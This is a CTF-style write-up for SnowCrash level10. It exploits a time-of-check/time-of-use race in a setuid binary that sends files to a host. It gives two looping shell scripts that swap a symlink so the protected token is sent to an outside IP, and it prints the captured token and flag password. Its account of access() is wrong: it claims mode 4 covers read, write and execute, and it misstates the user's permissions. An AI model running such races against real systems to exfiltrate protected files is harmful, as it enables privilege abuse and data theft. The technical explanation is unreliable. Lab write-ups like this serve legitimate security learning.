# Abstract

***

# Steps

## Initial indications

```shell
level10@SnowCrash:~$ ls -l
total 16
-rwsr-sr-x+ 1 flag10 level10 10817 Mar  5  2016 level10
-rw-------  1 flag10 flag10     26 Mar  5  2016 token
level10@SnowCrash:~$ find / -user flag10 -print 2>/dev/null
level10@SnowCrash:~$
```

As already seen in previous chapters we have an executable `level10` with the suid bit and owner _flag10_.
'token' is a file that belongs to user _flag10_ but has very limited permissions (read/write).

Let us now try to run the executable and see if we get additional hints:

```shell
level10@SnowCrash:~$ ltrace ./level10
__libc_start_main(0x80486d4, 1, 0xbffff7b4, 0x8048970, 0x80489e0 <unfinished ...>
printf("%s file host\n\tsends file to ho"..., "./level10"./level10 file host
	sends file to host if you have access to it
)                     = 65
exit(1 <unfinished ...>
+++ exited (status 1) +++
```
The executable needs more arguments passed by us (`file`, `host`).

Let's try it out with `token`:

```shell
level10@SnowCrash:~$ ltrace ./level10 token 10.12.18.112
__libc_start_main(0x80486d4, 3, 0xbffff7a4, 0x8048970, 0x80489e0 <unfinished ...>
access("token", 4)                                                             = -1
printf("You don't have access to %s\n", "token"You don't have access to token
)                               = 31
+++ exited (status 31) +++
```

We can see that `access` is checking for the **mode 4**, which includes `R_OK`(read), `W_OK` (write), and `X_OK` (exeucute). [[xxx]](https://man7.org/linux/man-pages/man2/access.2.html) We only have the permissions for read and write, which is equal to **mode 3**.

script1: 

```shell
while true; do
ln -sf /tmp/henne/file /tmp/henne/link
ln -sf ~/token /tmp/henne/link
done
```

script2:

```shell
while true; do
~/level10 /tmp/henne/link 10.12.18.112
done
```

token: feulo4b72j7edeahuete3no7c

pw for flag10: woupa2yuojeeaaed06riuj63c

***

# Sources

https://security.stackexchange.com/questions/42659/how-is-using-acces-opening-a-security-hole

https://unix.stackexchange.com/questions/151999/how-to-change-where-a-symlink-points

***

# Appendix